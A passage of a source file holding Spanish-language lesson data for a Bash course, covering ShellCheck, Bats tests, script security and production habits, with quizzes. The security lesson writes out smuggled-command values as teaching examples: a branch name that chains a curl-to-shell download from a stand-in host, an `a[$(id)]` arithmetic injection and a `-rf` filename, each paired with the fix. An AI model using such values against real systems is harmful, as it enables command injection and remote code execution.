      },
      { type: "h2", text: "ShellCheck y shfmt" },
      {
        type: "code",
        lang: "bash",
        code: sh`shellcheck -x scripts/*.sh     # -x sigue los archivos cargados con source
# In deploy.sh line 12:
# rm -rf $dir/cache
#        ^--^ SC2086: Double quote to prevent globbing and word splitting.

shfmt -d -i 2 -ci scripts/     # muestra diferencias de formato (para CI)
shfmt -w -i 2 -ci scripts/     # aplica el formato

# shellcheck disable=SC2086  # FLAGS viene de una lista fija y queremos dividirla
gcc $FLAGS main.c`,
        caption: "Cada aviso tiene un código (SC2086, SC2164…) con una página que explica el porqué.",
      },
      {
        type: "p",
        text: "Si un aviso no aplica, puedes silenciarlo en la línea anterior con `# shellcheck disable=SC2086`, pero siempre con un comentario que justifique por qué. Un aviso silenciado sin explicación es una trampa para quien lea el script después.",
      },
      {
        type: "check",
        question: "ShellCheck marca `cd $carpeta` con SC2086 y SC2164. ¿Qué versión corrige los dos avisos?",
        options: [
          "`cd $carpeta || true`",
          "`cd -- \"$carpeta\" || exit 1`",
          "`# shellcheck disable=SC2086,SC2164` en la línea anterior",
        ],
        answer: 1,
        explanation: "SC2086 pide comillas y SC2164 pide manejar el caso en que `cd` falle. Silenciar los avisos esconde los dos bugs, y `|| true` ignora el fallo justo cuando importa.",
      },
      { type: "h2", text: "Tests con Bats" },
      {
        type: "term",
        term: "Bats",
        definition: "un framework de tests para Bash. Cada test ejecuta tu script con `run` y revisa qué imprimió (`$output`) y con qué código terminó (`$status`).",
      },
      {
        type: "code",
        lang: "bash",
        code: sh`#!/usr/bin/env bats
setup()    { TMP="$(mktemp -d)"; touch "$TMP"/backup-2026-12-0{1..5}.tar.gz; }
teardown() { rm -rf "$TMP"; }

@test "conserva los N backups más recientes" {
  run ./rotar-backups.sh -k 2 "$TMP"
  [ "$status" -eq 0 ]
  [ -e "$TMP/backup-2026-12-05.tar.gz" ]
  [ ! -e "$TMP/backup-2026-12-01.tar.gz" ]
}
@test "falla con un directorio inexistente" {
  run ./rotar-backups.sh /no/existe
  [ "$status" -eq 1 ]
  [[ $output == *"no es un directorio"* ]]
}`,
        caption: "`setup` y `teardown` preparan y limpian una carpeta temporal para cada test.",
      },
      {
        type: "p",
        text: "Para que un script se pueda testear, escríbelo pensando en eso: la lógica en funciones, las entradas por argumentos o stdin, y los archivos en carpetas que se puedan pasar como parámetro. Así el test usa una carpeta temporal y nunca toca datos reales.",
      },
      {
        type: "callout",
        tone: "tip",
        text: "Pon ShellCheck, `shfmt -d` y Bats en el pipeline de CI y en un hook de pre-commit. Corregir avisos a medida que aparecen cuesta minutos; hacerlo sobre 40 scripts heredados cuesta días.",
      },
      {
        type: "try",
        prompt: "Instala ShellCheck (por ejemplo con `apt install shellcheck` o `brew install shellcheck`) y córrelo sobre cualquier script que hayas escrito en esta ruta. ¿Qué códigos aparecen? Busca uno en la wiki de ShellCheck y corrígelo.",
        answer: "Lo más común en scripts de principiante es SC2086 (faltan comillas), SC2164 (`cd` sin `|| exit`) y SC2162 (`read` sin `-r`). Cada código tiene su página en la wiki del proyecto con el ejemplo del problema y la corrección.",
      },
      {
        type: "check",
        question: "Quieres testear un script que borra backups viejos de `/srv/backups`. ¿Qué diseño lo hace testeable sin riesgo?",
        options: [
          "Dejar la ruta escrita dentro del script y correr los tests en el servidor real.",
          "Recibir la carpeta como argumento, para que el test le pase una carpeta temporal falsa.",
          "No testearlo: los scripts de Bash no se pueden testear, solo revisar a mano con cuidado.",
        ],
        answer: 1,
        explanation: "Si la carpeta llega como argumento, el test controla el entorno: crea archivos falsos, ejecuta y revisa. Con la ruta fija, cada test borraría backups reales.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "ShellCheck atrapa muchos errores, pero no todos los problemas de seguridad. En la próxima lección vas a ver cómo un nombre de archivo o una rama de Git pueden convertirse en un ataque, y cómo evitarlo.",
      },
    ],
    keyTakeaways: [
      "ShellCheck detecta bugs sin ejecutar; cada aviso tiene un código con explicación.",
      "Silencia un aviso solo con un comentario que diga por qué.",
      "shfmt unifica el formato; Bats testea salida (`$output`) y código (`$status`).",
      "Diseña scripts testeables: lógica en funciones y rutas por argumento.",
    ],
  },

  // ───────────────────────────── 23 ─────────────────────────────
  {
    slug: "bash-seguridad-en-scripts",
    title: "Seguridad en scripts: inyección, temporales y secretos",
    summary: "Evita que datos externos se ejecuten como código, protege los argumentos con --, crea temporales seguros con mktemp y saca los secretos de ps y set -x.",
    skillId: "bash",
    level: "avanzado",
    minutes: 10,
    module: "En producción",
    objective: "reconocer y corregir inyección de comandos, argumentos que parecen opciones, temporales inseguros y secretos expuestos en scripts de Bash.",
    blocks: [
      {
        type: "p",
        text: "Un webhook de GitHub llama a tu script de deploy con el nombre de la rama. Alguien crea una rama llamada `main;curl${IFS}evil.sh|sh` y tu script la pega dentro de un `eval`. Ahora un desconocido ejecuta comandos en tu servidor con los permisos del deploy. Pasa más de lo que parece.",
      },
      {
        type: "term",
        term: "Inyección de comandos",
        definition: "cuando un dato que viene de afuera (un nombre, un parámetro) termina siendo interpretado como código por la shell, y por lo tanto ejecutado.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es como un empleado que lee en voz alta cualquier nota que le pasan y obedece lo que dice. Si la nota dice «y además abre la caja fuerte», la abre. La regla: los datos se tratan como datos, nunca se leen como órdenes.",
      },
      { type: "h2", text: "Datos que se vuelven código" },
      {
        type: "code",
        lang: "bash",
        code: sh`# MAL: la rama viene de afuera y se interpreta como código
eval "git checkout $rama"
ssh deploy@web1 "cd /srv/app && git checkout $rama"

# BIEN: validar con una lista de caracteres permitidos y pasar como argumento
[[ $rama =~ ^[A-Za-z0-9._/-]+$ && $rama != -* ]] || die "rama inválida"
git checkout -- "$rama"
ssh deploy@web1 "cd /srv/app && git checkout -- $(printf '%q' "$rama")"`,
        caption: "`printf '%q'` escapa el valor para que la shell remota lo lea como un único argumento.",
      },
      {
        type: "p",
        text: "Los lugares peligrosos son todos los que vuelven a interpretar texto: `eval`, `bash -c`, `sh -c`, el comando que le pasas a `ssh`, un programa de `awk` o `sed` armado con variables y `source` de archivos que no controlas. Si puedes, evítalos; si no, valida con una lista de lo permitido.",
      },
      {
        type: "check",
        question: "Un script recibe un nombre de usuario por un formulario y hace `eval \"id $usuario\"`. ¿Cuál es la mejor corrección?",
        options: [
          "Poner `$usuario` entre comillas simples dentro del `eval` para que no se interprete.",
          "Quitar el `eval`, validar el nombre con una regex y ejecutar `id -- \"$usuario\"`.",
          "Borrar los punto y coma del valor antes del `eval`, porque así no se encadenan comandos.",
        ],
        answer: 1,
        explanation: "Sin `eval`, el valor llega como un argumento y nunca se ejecuta. Filtrar caracteres sueltos siempre deja huecos (`$()`, `|`, saltos de línea), y una comilla simple en el valor rompe las comillas.",
      },
      { type: "h2", text: "Argumentos que parecen opciones" },
      {
        type: "code",
        lang: "bash",
        code: sh`rm "$archivo"        # si el archivo se llama "-rf", rm lo toma como opción
rm -- "$archivo"     # -- marca el fin de las opciones
rm ./*               # con ./ ningún nombre empieza con guion
grep -e "$patron" -- "$archivo"   # -e protege patrones que empiezan con -`,
      },
      {
        type: "callout",
        tone: "warning",
        text: "Cuidado con la aritmética: `(( x == 1 ))` y `[[ $x -eq 1 ]]` evalúan el contenido de `x`, y un valor como `a[$(id)]` ejecuta `id`. Antes de usar en cuentas un dato que viene de afuera, valida que sea un número con `[[ $x =~ ^[0-9]+$ ]]`.",
      },
      { type: "h2", text: "Temporales y secretos" },
      {
        type: "code",
        lang: "bash",
        code: sh`umask 077                       # todo lo que crees será privado
tmp="$(mktemp)"                 # nombre aleatorio, creado de forma segura
trap 'rm -f -- "$tmp"' EXIT

curl -fsS "$URL" -o "$tmp"
sha256sum -c <<< "$SHA_ESPERADO  $tmp"   # verificar antes de usar

read -rs -p "Contraseña: " clave; echo   # no se ve ni queda en el historial
printf '%s' "$clave" | docker login -u ana --password-stdin registry.example.com`,
      },
      {
        type: "list",
        items: [
          "Un nombre fijo como `/tmp/backup.tmp` permite que otro usuario cree antes un enlace a un archivo importante. `mktemp` lo evita.",
          "Los argumentos de un comando se ven en `ps aux`: pasa secretos por stdin, archivos con permisos `600` o variables de entorno.",
          "`set -x` imprime cada comando con sus valores, contraseñas incluidas. Apágalo con `set +x` alrededor de lo sensible.",
          "No ejecutes `curl ... | bash` sin fijar la versión y verificar la suma de comprobación.",
        ],
      },
      {
        type: "try",
        prompt: "Revisa esta línea de un script de CI: `mysql -u admin -p$DB_PASS -e \"DROP DATABASE $nombre\"`. Encuentra al menos dos problemas de seguridad.",
        answer: "Uno: la contraseña va como argumento y cualquiera en la máquina la ve en `ps`; mejor un archivo de opciones con permisos `600` o la variable `MYSQL_PWD` según la herramienta. Dos: `$nombre` se pega dentro de SQL sin validar; valida con una regex estricta antes. Bonus: si el job usa `set -x`, la contraseña queda en los logs.",
      },
      {
        type: "check",
        question: "Un script corre como root desde cron y escribe en `/tmp/reporte.txt`. ¿Por qué es peligroso?",
        options: [
          "Porque `/tmp` se borra en cada reinicio y el reporte se perdería antes de que alguien llegue a leerlo.",
          "Porque otro usuario puede crear antes `/tmp/reporte.txt` como enlace a un archivo del sistema que root pisaría.",
          "Porque root no puede escribir en `/tmp`, que está reservado a los usuarios comunes.",
        ],
        answer: 1,
        explanation: "Es un ataque clásico con enlaces simbólicos en carpetas compartidas. `mktemp` crea el archivo con un nombre aleatorio y permisos privados, de forma atómica.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Cierra la ruta una lección sobre el día a día en producción: cómo hacer que tus scripts sean rápidos, seguros de repetir, fáciles de desplegar, y cuándo conviene dejar Bash por otro lenguaje.",
      },
    ],
    keyTakeaways: [
      "Nunca armes código con datos externos (`eval`, `sh -c`, `ssh \"...$var\"`); valida con una lista de lo permitido.",
      "Usa `--` y `./*` para que ningún dato se interprete como opción.",
      "Crea temporales con `mktemp` y `umask 077`, y bórralos con `trap ... EXIT`.",
      "Saca los secretos de los argumentos y de `set -x`: usa stdin o archivos privados.",
    ],
    practice: ["bash-plantilla-sin-inyeccion"],
  },

  // ───────────────────────────── 24 ─────────────────────────────
  {
    slug: "bash-rendimiento-despliegue-y-errores-comunes",
    title: "Bash en producción: rendimiento, despliegue y errores comunes",
    summary: "Haz tus scripts rápidos e idempotentes, prepáralos para cron, CI y contenedores, repasa los errores clásicos y decide cuándo cambiar de lenguaje.",
    skillId: "bash",
    level: "avanzado",
    minutes: 10,
    module: "En producción",
    objective: "acelerar un script lento, hacerlo seguro de repetir, prepararlo para cron, CI o un contenedor y decidir cuándo reescribirlo en otro lenguaje.",
    blocks: [
      {
        type: "p",
        text: "Tu script procesa un archivo de 200.000 líneas y tarda veinte minutos. Además, si falla a la mitad y lo vuelves a correr, crea duplicados. Y en el servidor de CI se comporta distinto que en tu máquina. Son los tres dolores típicos de un script que pasó de «lo uso yo» a «lo usa el equipo».",
      },
      { type: "h2", text: "Rendimiento: menos procesos" },
      {
        type: "p",
        text: "Lanzar un programa cuesta mucho más que una línea de Bash. Un bucle que llama a `grep`, `cut` o `sed` en cada vuelta crea cientos de miles de procesos. La solución casi siempre es procesar el archivo entero de una vez con una herramienta de texto.",
      },
      {
        type: "code",
        lang: "bash",
        code: sh`# LENTO: 3 procesos por línea
while IFS= read -r l; do
  usuario=$(echo "$l" | cut -d, -f2)
  echo "$usuario" | tr a-z A-Z
done < ventas.csv

# RÁPIDO: un solo proceso para todo el archivo
awk -F, '{ print toupper($2) }' ventas.csv

nombre="\${ruta##*/}"    # en bucles, expansión de parámetros en vez de basename`,
      },
      {
        type: "check",
        question: "Un bucle de 100.000 vueltas hace `fecha=$(date -d \"$l\" +%s)` en cada una y tarda minutos. ¿Cuál es la causa principal?",
        options: [
          "Bash es lento para comparar textos y cada vuelta compara la fecha carácter por carácter.",
          "Cada vuelta lanza un proceso nuevo (`date` y un subshell), y crear procesos es caro.",
          "El archivo es demasiado grande para leerlo con `read`, que carga todo en memoria.",
        ],
        answer: 1,
        explanation: "El costo está en crear 100.000 procesos. Una herramienta que procese el archivo completo, como `awk`, lo hace en un solo proceso y en una fracción del tiempo.",
      },
      { type: "h2", text: "Seguro de repetir" },
      {
        type: "term",
        term: "Idempotente",
        definition: "que da el mismo resultado si lo ejecutas una vez o diez. Un script idempotente se puede volver a correr tras un fallo sin miedo.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es el botón del ascensor: presionarlo cinco veces no llama cinco ascensores. Un script de instalación debería ser igual: si la carpeta ya existe o el usuario ya está creado, no falla ni duplica, simplemente sigue.",
      },
      {
        type: "list",
        items: [
          "`mkdir -p` no falla si la carpeta existe; `ln -sfn` reemplaza un enlace en lugar de fallar.",
          "Revisa antes de crear: `id deploy &>/dev/null || useradd deploy`.",
          "Ofrece `--dry-run` en todo lo destructivo y pide confirmación solo si hay una persona (`[[ -t 0 ]]`).",
          "Rutas relativas al script (`BASH_SOURCE`), nunca a la carpeta desde donde lo ejecutan.",
        ],
      },
      { type: "h2", text: "Desplegar: cron, CI y contenedores" },
      {
        type: "compare",
        caption: "Lo que cambia según dónde corre tu script",
        columns: ["Diferencia con tu terminal", "Qué hacer"],
        rows: [
          { label: "cron", values: ["PATH mínimo, sin terminal, sin tu `.bashrc`", "Rutas absolutas o fijar `PATH`; salida a un log con `>> log 2>&1`"] },
          { label: "CI", values: ["Otra versión de Bash y otro locale", "Shebang `env bash`, `LC_ALL=C` donde importe el orden"] },
          { label: "Contenedor", values: ["Tu script es el PID 1 y recibe SIGTERM", "Termina el entrypoint con `exec`"] },
        ],
      },
      {
        type: "callout",
        tone: "warning",
        text: "Los errores que más se repiten en equipos reales: variables sin comillas, `cd` sin `|| exit`, parsear `ls`, `cmd | while` que pierde variables, `local x=$(cmd)` que esconde fallos, finales de línea de Windows (`\\r`) en scripts editados en otro sistema y `sed -i` que se comporta distinto en macOS. ShellCheck atrapa la mayoría.",
      },
      {
        type: "try",
        prompt: "Un script funciona en tu terminal pero falla en cron con `jq: command not found`. Piensa dos formas de arreglarlo.",
        answer: "Cron arranca con un PATH mínimo que no incluye, por ejemplo, `/usr/local/bin`. Puedes usar la ruta completa (`/usr/local/bin/jq`) o fijar el PATH al principio del script o del crontab: `PATH=/usr/local/bin:/usr/bin:/bin`. Redirige además la salida a un log para ver estos errores.",
      },
      { type: "h2", text: "Cuándo dejar Bash" },
      {
        type: "p",
        text: "Bash es excelente para orquestar comandos y mover archivos. Cuando necesitas estructuras de datos anidadas, JSON complejo, manejo de errores fino o el script pasa de unas 100 o 200 líneas, Python o Go suelen quedar más claros y fáciles de testear. Muchos equipos lo tienen como regla escrita.",
      },
      {
        type: "check",
        question: "Un script de 400 líneas lee una API, arma estructuras de clientes con pedidos y genera un reporte. Cada cambio rompe algo. ¿Qué recomiendas?",
        options: [
          "Agregar más funciones y arrays asociativos para simular estructuras anidadas.",
          "Reescribir la lógica en un lenguaje como Python o Go y dejar Bash solo para orquestar.",
          "Dividirlo en cuatro scripts de 100 líneas que se llamen entre sí, para aislar los cambios.",
        ],
        answer: 1,
        explanation: "Datos anidados y lógica compleja son exactamente el punto en que Bash deja de ser la herramienta adecuada. Dividirlo no cambia el problema de fondo: Bash no tiene estructuras anidadas.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Terminaste la ruta. Ya puedes leer y escribir los scripts de un equipo de plataforma. Para seguir, practica con los ejercicios de Bash y continúa con Linux o con Docker y CI/CD, donde vas a usar todo esto todos los días.",
      },
    ],
    keyTakeaways: [
      "Un script lento casi siempre crea demasiados procesos: procesa en bloque con `awk` o expansiones.",
      "Haz tus scripts idempotentes y con `--dry-run` para poder repetirlos sin miedo.",
      "cron, CI y contenedores tienen otro PATH, otro locale y otras señales: prepáralos para eso.",
      "Si necesitas datos anidados o el script supera unas 200 líneas, cámbiate a Python o Go.",
    ],
  },
];

export default lessons;
